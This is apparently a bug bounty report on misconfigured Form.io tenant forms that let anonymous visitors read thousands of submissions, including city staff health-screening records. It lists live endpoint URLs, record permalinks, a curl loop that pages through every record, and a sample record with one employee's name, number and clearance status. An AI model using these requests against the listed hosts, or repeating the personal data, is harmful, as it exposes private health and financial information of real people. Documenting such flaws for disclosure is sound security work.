# Critical PII Leak: 5,706 unauthenticated submission records exposed on *.form.io (5,601 employee health records)

![Severity](https://img.shields.io/badge/Severity-Critical-red)
![CVSS](https://img.shields.io/badge/CVSS_3.1-9.5-critical)
![Records](https://img.shields.io/badge/Records-5%2C706-purple)
![Auth](https://img.shields.io/badge/Auth-None-brightgreen)

| | |
|---|---|
| **Program / asset** | Form.io — wildcard `*.form.io` |
| **Class** | Broken access control → sensitive data exposure (CWE-200, CWE-359) |
| **Severity** | **Critical** |
| **CVSS 3.1** | `AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N` = **9.5** (7.5 if Scope is scored Unchanged) |
| **Authentication** | None |
| **Records** | **5,706+** across 4 tenants; **5,601** employee health records |
| **Researchers** | [Pallavii5](https://github.com/Pallavii5), Palalvi |
| **Date** | 2026-12-13 |
| **Evidence** | [Repo](https://github.com/Pallavii5/formio-pii-bug-bounty) · [screenshots](screenshots/) · [evidence](evidence/) · [poc.sh](poc.sh) |

---

## 1. Summary

Four tenant projects under the `*.form.io` wildcard expose their form submissions to **unauthenticated** visitors. A plain `GET` — no account, cookie, or token — returns complete records: employee names, employee numbers, departments, work locations, health-clearance status, applicant emails/phones, business addresses, tax numbers, and financial data.

**5,706+ records are confirmed**, led by **5,601 City of San Francisco staff health-screening records** and **91 cannabis grant applicants**. The issue is caused by the forms' **Submission Access → Read All** rule including the project's **Anonymous** role. `/access` publishes the rule and the form paths publicly, so the whole data set is discoverable from one request.

---

## 2. Why this is Critical

- **Volume:** thousands of real records, not a single object.
- **Sensitivity:** employee health-clearance status, applicant tax/financial data, health-risk answers, personal emails/phones.
- **Zero friction:** no login, no API key, no rate-limit gate.
- **Discoverability:** `/access` lists every form and its rules; one request reveals the targets.
- **Bulk export:** `?limit`/`?skip` pages the entire collection; per-record permalinks also work.
- **Compliance exposure:** employee health data is sensitive under CCPA/CPRA (and GDPR where applicable).

---

## 3. Affected assets

| # | Host | Form | Records | Direct URL |
|---|---|---|---|---|
| 1 | `sfds.form.io` | `checkyourhealthforcitystaffv2` | **5,601** | https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1000 |
| 2 | `sfds.form.io` | `cannabisgrantapplication` | **91** | https://sfds.form.io/cannabisgrantapplication/submission?limit=100 |
| 3 | `sfds.form.io` | `vaccine-signups` | **2** | https://sfds.form.io/vaccine-signups/submission |
| 4 | `s9.form.io` | `s9demouserform` | 1 | https://s9.form.io/s9demouserform/submission |
| 5 | `s9.form.io` | `cpuserform` | 1 | https://s9.form.io/cpuserform/submission |
| 6 | `s9.form.io` | `hoereports` | 1 | https://s9.form.io/hoereports/submission |
| 7 | `s9.form.io` | `hoe/order` | 2 | https://s9.form.io/hoe/order/submission |
| 8 | `nufsmbsa.form.io` | `bsalabdatabase` | 4 | https://nufsmbsa.form.io/bsalabdatabase/submission |
| 9 | `carelogic.form.io` | `user` | 3 | https://carelogic.form.io/user/submission |

Access documents: https://sfds.form.io/access · https://s9.form.io/access · https://nufsmbsa.form.io/access · https://carelogic.form.io/access

---

## 4. Steps to Reproduce

**No login, cookie, token, or header is required.**

1. Open https://sfds.form.io/access and note the anonymous role:

   ```json
   {"_id":"5e6febe6392a754cb3cf954d","title":"Anonymous","default":true}
   ```

2. Open the health-screening submissions:

   https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=3

   Response: HTTP `200` with full records, e.g.

   ```json
   {
     "panel2Firstname": "Guevara",
     "panel2PanelLastName": "Steve",
     "panel2DsWnumber": "210510",
     "panel2Department1": "dpwGsaPublicWorks",
     "panel2Division1": "Division of Survey",
     "panel7FieldsetAddressline1": "49SVN  3rd Floor",
     "cleartowork": "yes"
   }
   ```

3. Count the records (limit caps at 1000):

   ```bash
   for s in 0 1000 2000 3000 4000 5000; do
     curl -s "https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=1000&skip=$s" | jq 'length'
   done
   # 1000 1000 1000 1000 1000 601  →  5,601 records
   ```

4. Open the cannabis applicant submissions (91 records):

   https://sfds.form.io/cannabisgrantapplication/submission?limit=100

5. Open the vaccine signups (2 records):

   https://sfds.form.io/vaccine-signups/submission

6. Open the other tenants:

   https://s9.form.io/s9demouserform/submission · https://s9.form.io/hoe/order/submission · https://nufsmbsa.form.io/bsalabdatabase/submission · https://carelogic.form.io/user/submission

7. Open a single record (HTTP `200`):

   https://sfds.form.io/checkyourhealthforcitystaffv2/submission/608326073aaba79d425bebfe

8. Confirm no authentication is sent at any step.

**One-liner:**

```bash
curl -s 'https://sfds.form.io/checkyourhealthforcitystaffv2/submission?limit=3' | jq .
```

A runnable script is in [`poc.sh`](poc.sh).

---

## 5. Proof of Concept — screenshots

All captured on 2026-12-13 from a clean browser session with no login.

### 5.1 Raw API response

![Raw JSON](screenshots/00-raw-json.png)

### 5.2 5,601 employee health-screening records

![SFDS health](screenshots/01-sfds-health.png)

### 5.3 91 cannabis grant applicants

![SFDS cannabis](screenshots/02-sfds-cannabis.png)

### 5.4 Vaccine signups (health data)

![SFDS vaccine](screenshots/03-sfds-vaccine.png)

### 5.5 s9 user records

![s9 users](screenshots/04-s9-users.png)

### 5.6 s9 customer orders

![s9 orders](screenshots/05-s9-orders.png)

### 5.7 Northwestern lab PI database

![NUFSMBSA](screenshots/06-nufsmbsa-lab.png)

### 5.8 CareLogic user emails

![CareLogic](screenshots/07-carelogic-users.png)

### 5.9 The public access matrix that causes it

![Access matrix](screenshots/08-sfds-access.png)

---

## 6. Expected vs. Actual Behavior

**Expected:** submissions on a data-collection form should require the configured role (e.g. Authenticated); anonymous requests should receive `401` or a reduced public projection.

**Actual:** anonymous `GET /{form}/submission` returns `200` with every submission and all fields.

The responsible rule:

```json
{ "type": "read_all", "roles": ["5e6febe6392a754cb3cf954d"] }
```

---

## 7. Impact

| Data | Records | Fields |
|---|---:|---|
| SF staff health screening | 5,601 | name, employee number, department, division, work location, health-clearance status |
| Cannabis grant applicants | 91 | name, email, phone, business name/address, ownership %, tax number, licence types, rent/financial plans |
| Vaccine signups | 2 | name, email, phone, job, ZIP, age, health-risk answers, insurance carrier |
| s9 users/orders | 5 | names, emails, customer address/phone, Drive/Airtable IDs |
| NUFSMBSA lab database | 4 | PI name/email, department, room, research admins, chart strings |
| CareLogic users | 3 | emails |

No authentication is required, so the data is harvestable in bulk in minutes and joinable with other datasets for phishing, spam, or identity correlation. Employee health information is sensitive under CCPA/CPRA and GDPR where applicable.

---

## 8. Root cause

Each form's `submissionAccess` has a `read_all` entry whose `roles` includes the project's anonymous role. Requests without a JWT receive that role, so the listing passes. `/access` is public and reveals both the rule and the form paths.

| Project | Anonymous role ID |
|---|---|
| `sfds.form.io` | `5e6febe6392a754cb3cf954d` |
| `s9.form.io` | `5a24458eb2958800016271d1` |
| `nufsmbsa.form.io` | `6070af9e8b7b915ae22012e1` |
| `carelogic.form.io` | `5cf7c4c6836bafb8d6b3717b` |

---

## 9. Remediation

1. **Per form:** Form.io builder → **Form → Access → Submissions → Read All** → replace *Anonymous* with *Authenticated* (or a specific role). Keep **Read Own** if users should see their own submissions.
2. **Via API:**

   ```bash
   curl -s -H "x-jwt-token: $TOKEN" "https://sfds.form.io/form/<FORM_ID>" -o form.json
   jq --arg auth "<AUTHENTICATED_ROLE_ID>" \
     '(.submissionAccess[] | select(.type=="read_all") | .roles) = [$auth]' \
     form.json > form.fixed.json
   curl -s -X PUT -H "x-jwt-token: $TOKEN" -H "Content-Type: application/json" \
     "https://sfds.form.io/form/<FORM_ID>" -d @form.fixed.json
   ```

3. **Verify:** the anonymous URL returns `401`, and `/access` no longer lists the anonymous role under `read_all`.
4. **Interim:** minimise fields on public forms or split public lookup data from private records.

---

## 10. Bounty request

Given the confirmed volume (**5,706+ records**), the sensitivity (**employee health data, applicant tax/financial data, health-risk answers**), and the fact that access requires **no authentication at all**, I believe this falls in the **High/Critical** range of the program. I would like to request a bounty at that level.

Happy to provide any additional evidence, re-test after the fix, or coordinate on disclosure.

---

## 11. Evidence

- **Repo:** https://github.com/Pallavii5/formio-pii-bug-bounty
- **Illustrated draft:** [DRAFT-REPORT.md](DRAFT-REPORT.md)
- **Technical analysis:** [TECHNICAL-REPORT.md](TECHNICAL-REPORT.md)
- **PoC script:** [poc.sh](poc.sh)
- **Raw JSON:** [evidence/](evidence/)
- **Screenshots:** [screenshots/](screenshots/)

Sample record permalinks (all HTTP `200`, no auth):

| Record | URL |
|---|---|
| SF health | https://sfds.form.io/checkyourhealthforcitystaffv2/submission/608326073aaba79d425bebfe |
| Cannabis | https://sfds.form.io/cannabisgrantapplication/submission/5f88b277658daf0eeab36c0f |
| Vaccine | https://sfds.form.io/vaccine-signups/submission/600b1169dc7abd2f078518bc |
| s9 user | https://s9.form.io/s9demouserform/submission/5dfd35bc6c404f2596e2ac9e |
| NU lab | https://nufsmbsa.form.io/bsalabdatabase/submission/61927913dce533363a5ca363 |
| CareLogic | https://carelogic.form.io/user/submission/5d08dd020952e421e0f41240 |

---

## 12. Timeline

| Date | Event |
|---|---|
| 2026-12-12 | Discovery during wildcard recon (`*.form.io`) |
| 2026-12-13 | Counts and evidence confirmed; screenshots captured |
| 2026-12-13 | Report emailed to `security@form.io` (ack received) |
| 2026-12-13 | Final submission report published |

---

## 13. Pre-submission checklist

- [x] Specific title with impact (Critical PII leak, 5,706 records)
- [x] Numbered, reproducible steps with direct URLs
- [x] Proof-of-concept screenshots for every affected form
- [x] Expected vs. actual behavior
- [x] Impact with record counts and data classes
- [x] Root cause with exact role IDs
- [x] Remediation and verification
- [x] Bounty request
- [x] Scope verified: `*.form.io` wildcard, read-only GETs

*Researchers: Pallavii5, Palalvi · contact@hexasentra.com*
